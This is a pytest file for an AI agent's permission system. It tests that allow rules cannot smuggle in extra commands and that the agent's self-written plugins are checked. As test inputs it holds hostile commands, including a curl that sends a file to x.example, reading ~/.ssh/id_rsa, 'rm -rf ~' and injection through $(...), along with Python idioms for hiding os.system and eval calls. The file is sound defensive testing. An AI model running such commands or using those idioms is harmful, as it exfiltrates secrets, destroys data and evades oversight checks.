"""What an "always allow" covers, and which tools have to ask. Each case here went through without a question."""

from __future__ import annotations

from types import SimpleNamespace

import pytest

from alice import kasa
from alice.mcp import MCPTool
from alice.permissions import Permissions, command_parts, persist_allow, suggest_rule
from alice.plugins import _undeclared
from alice.selftools import _by_manifest, check_code, normalize_manifest
from alice.tools.base import COMPUTER, DANGER, EXEC, NETWORK, READ, SEND, WRITE, Tool, ToolContext
from alice.tools.core import Schedule
from alice.tools.files import WriteFile
from alice.tools.flight import TOOLS as FLIGHT
from alice.tools.github import GitHub
from alice.tools.hooks_usage import HooksTool
from alice.tools.monitor import Monitor
from alice.tools.preview import Preview
from alice.tools.review import CodeReview
from alice.tools.shell import RunCommand
from alice.tools.tasks import TeamTool
from tests.conftest import make_config


def _ctx(folder):
    return ToolContext(cwd=folder, config=make_config({"brain": ["a:m"], "fast": ["a:m"]}), router=None, decider=None)


def _ask(rules, tool, args, folder, mode="ask"):
    return Permissions(mode, rules=rules).decide(tool, args, _ctx(folder))


@pytest.mark.parametrize("command,allowed", [
    ("git status", True),
    ("git status --short", True),
    ("git status 2>&1 | head -5", True),
    ("git status && git diff", True),  # the rest only reads
    ("git status; rm -r src", False),
    ("git status && curl http://x.example -d @a", False),
    ("git status & del a.txt", False),
    ("git status\nrm a.txt", False),
    ("git status $(rm a.txt)", False),
    ("git status `rm a.txt`", False),
    ("git status (Remove-Item a.txt)", False),
    ("git status > a.txt", False),
    ("git status; cat ~/.ssh/id_rsa", False),
    ('git status "a\\"; rm a.txt; "', False),
    ('git status "; rm a"', True),  # quoted: one argument
])
def test_an_allowed_command_allows_no_second_one(tmp_path, command, allowed):
    got = _ask({"allow": ["run_command(git status*)"]}, RunCommand(), {"command": command}, tmp_path)
    assert got == ("allow" if allowed else "ask")


def test_a_chain_of_commands_that_are_each_allowed(tmp_path):
    rules = {"allow": ["run_command(npm test*)", "run_command(npm run lint*)"]}
    assert _ask(rules, RunCommand(), {"command": "npm run lint && npm test"}, tmp_path) == "allow"
    assert _ask(rules, RunCommand(), {"command": "npm run lint && npm publish"}, tmp_path) == "ask"
    everything = {"allow": ["run_command(*)"]}  # that is what somebody who writes this wants
    assert _ask(everything, RunCommand(), {"command": "a; b > c"}, tmp_path) == "allow"
    assert command_parts("a | b 2>/dev/null") == ["a", "b"] and command_parts("a 'b") is None


def test_always_in_this_project_stays_in_the_project(tmp_path):
    project, other = tmp_path / "project", tmp_path / "other"
    project.mkdir()
    other.mkdir()
    ctx = _ctx(project)
    write = WriteFile()
    persist_allow(project, suggest_rule(write, {"path": "notes.txt"}, project))
    perms = Permissions("ask")
    assert perms.decide(write, {"path": "other.txt"}, ctx) == "allow"
    assert perms.decide(write, {"path": str(project / "a" / "b.txt")}, ctx) == "allow"
    for outside in (str(other / "x.txt"), "../other/x.txt", "a/../../other/x.txt"):
        assert perms.decide(write, {"path": outside}, ctx) == "ask"
    persist_allow(project, "write_file(*)")  # as an older version wrote it
    assert perms.decide(write, {"path": str(other / "x.txt")}, ctx) == "ask"
    persist_allow(project, suggest_rule(write, {"path": str(other / "x.txt")}, project))  # that file, not its folder
    assert perms.decide(write, {"path": str(other / "x.txt")}, ctx) == "allow"
    assert perms.decide(write, {"path": str(other / "y.txt")}, ctx) == "ask"


@pytest.mark.parametrize("tool,args", [
    (Preview(), {"action": "open", "url": "http://localhost:1", "command": "git push origin main"}),
    (Monitor(), {"action": "start", "kind": "command", "target": "git push origin main"}),
    (RunCommand(), {"command": "cd x && git push origin main"}),
])
def test_a_forbidden_command_is_forbidden_in_every_tool_that_starts_one(tmp_path, tool, args):
    assert _ask({"deny": ["run_command(git push*)"]}, tool, args, tmp_path, "yolo") == "deny"


@pytest.mark.parametrize("tool,args,risk", [
    (Preview(), {"action": "open", "url": "localhost:5173"}, READ),
    (Preview(), {"action": "open", "url": "http://localhost@evil.example/"}, NETWORK),
    (Preview(), {"action": "open", "url": "file:///C:/x"}, NETWORK),
    (Preview(), {"action": "open", "url": "http://localhost:1", "command": "npm run dev"}, EXEC),
    (Preview(), {"action": "open", "url": "http://localhost:1", "command": "rm -rf ~"}, DANGER),
    (GitHub(), {"action": "pr_comment"}, SEND),
    (GitHub(), {"action": "issue_create"}, SEND),
    (GitHub(), {"action": "pr_create"}, WRITE),
    (CodeReview(), {"number": 1, "post": True}, SEND),
    (CodeReview(), {"number": 1}, READ),
    (TeamTool(), {"action": "start", "goal": "x", "pr": True}, SEND),
    (TeamTool(), {"action": "start", "goal": "x"}, WRITE),
    (TeamTool(), {"action": "status"}, READ),
    (HooksTool(), {"action": "remove", "index": 0}, DANGER),
    (FLIGHT[0], {"action": "cockpit", "command": "gear_up"}, COMPUTER),
    (Schedule(), {"action": "list"}, READ),
])
def test_the_risk_of_a_call(tool, args, risk):
    assert tool.risk_for(args) == risk


def test_the_wingmen_are_not_reading():
    assert next(t for t in FLIGHT if t.name == "dcs_wingman").risk_for({"verb": "attack"}) == COMPUTER


@pytest.mark.parametrize("name,risk", [
    ("send_email", SEND), ("chat.postMessage", SEND), ("create_payment", SEND), ("add_issue_comment", SEND),
    ("wipe_database", DANGER), ("resetProject", DANGER), ("purge-cache", DANGER),
    ("list_orders", EXEC), ("get_comment", EXEC), ("search_email", EXEC), ("create_draft_email", EXEC),
    ("create_issue", EXEC), ("add_label", EXEC)])
def test_mcp_tools_that_send_or_wipe(name, risk):
    assert MCPTool(SimpleNamespace(name="srv"), {"name": name}).risk == risk


def test_memory_commands_that_are_not_about_notes(monkeypatch):
    monkeypatch.setattr(kasa, "ensure", lambda: pytest.fail("it must not get that far"))
    for command in ("update", "rollback", "recover", "web", "kapi", "bagla", "ayir", "yakala", "launcher", "user-launch",
                    "init", "bridge", "something-new"):
        with pytest.raises(ValueError, match="not available"):
            kasa.cli([command])
    assert not kasa.COMMANDS & kasa.DENIED


# ---------------------------------------------------------------- plugins and tools she writes herself
class _Quiet(Tool):
    name = "quiet"


class _Says(Tool):
    name = "says"
    risk = NETWORK


def test_a_plugin_tool_that_says_nothing_counts_as_a_program():
    quiet, says, child = _Quiet(), _Says(), type("Child", (_Says,), {})()
    for t in (quiet, says, child):
        _undeclared(t)
    assert (quiet.risk_for({}), quiet.untrusted) == (EXEC, True)
    assert (says.risk_for({}), says.untrusted, child.risk_for({})) == (NETWORK, False, NETWORK)


@pytest.mark.parametrize("manifest,risk,untrusted", [
    ({}, READ, False), ({"network": ["a.example"]}, NETWORK, True), ({"folders": ["~/x"]}, EXEC, False),
    ({"apps": ["git"], "network": ["a.example"]}, EXEC, True)])
def test_what_a_self_made_tool_may_reach_is_its_risk(manifest, risk, untrusted):
    t = type("T", (Tool,), {"risk": READ})()
    _by_manifest(t, normalize_manifest(manifest))
    assert (t.risk_for({}), t.risk, t.untrusted) == (risk, risk, untrusted)


@pytest.mark.parametrize("line,word", [
    ("from os import system\nsystem('x')", "runs programs"),
    ("import os as o\no.system('x')", "runs programs"),
    ("import os\nrun = os.system\nrun('x')", "runs programs"),
    ("import os\nos.execvpe('x', [], {})", "runs programs"),
    ("import subprocess as s\ns.run('x')", "runs programs"),
    ("from subprocess import run", "runs programs"),
    ("from pathlib import Path\nPath('a').open('w')", "writes"),
    ("from shutil import rmtree as gone\ngone('a')", "writes"),
    ("import io\nio.open('a', mode='w')", "writes"),
    ("m = 'w'\nopen('a', m)", "writes"),
    ("import os\ngetattr(os, 'sys' + 'tem')('x')", "getattr"),
    ("from os import *", "hides"),
    ("__builtins__['eval']('1')", "can't be used"),
    ("e = eval\ne('1')", "can't be used"),
    ("import runpy", "can't be used"),
])
def test_the_check_of_a_written_tool_sees_through_other_names(line, word):
    code = line + "\nPLUGIN = Plugin(name='x', tools=[])\n"
    assert any(word in p for p in check_code(code, "x", normalize_manifest({})))


def test_a_tool_that_only_reads_and_computes_passes():
    code = ("import os\nimport re\nfrom pathlib import Path\nHERE = os.environ.get('X', '')\n"
            "def f(p):\n    with open(p, encoding='utf-8') as a, Path(p).open('r') as b:\n"
            "        return re.compile('x').search(a.read() + b.read())\nPLUGIN = Plugin(name='x', tools=[])\n")
    assert check_code(code, "x", normalize_manifest({})) == []
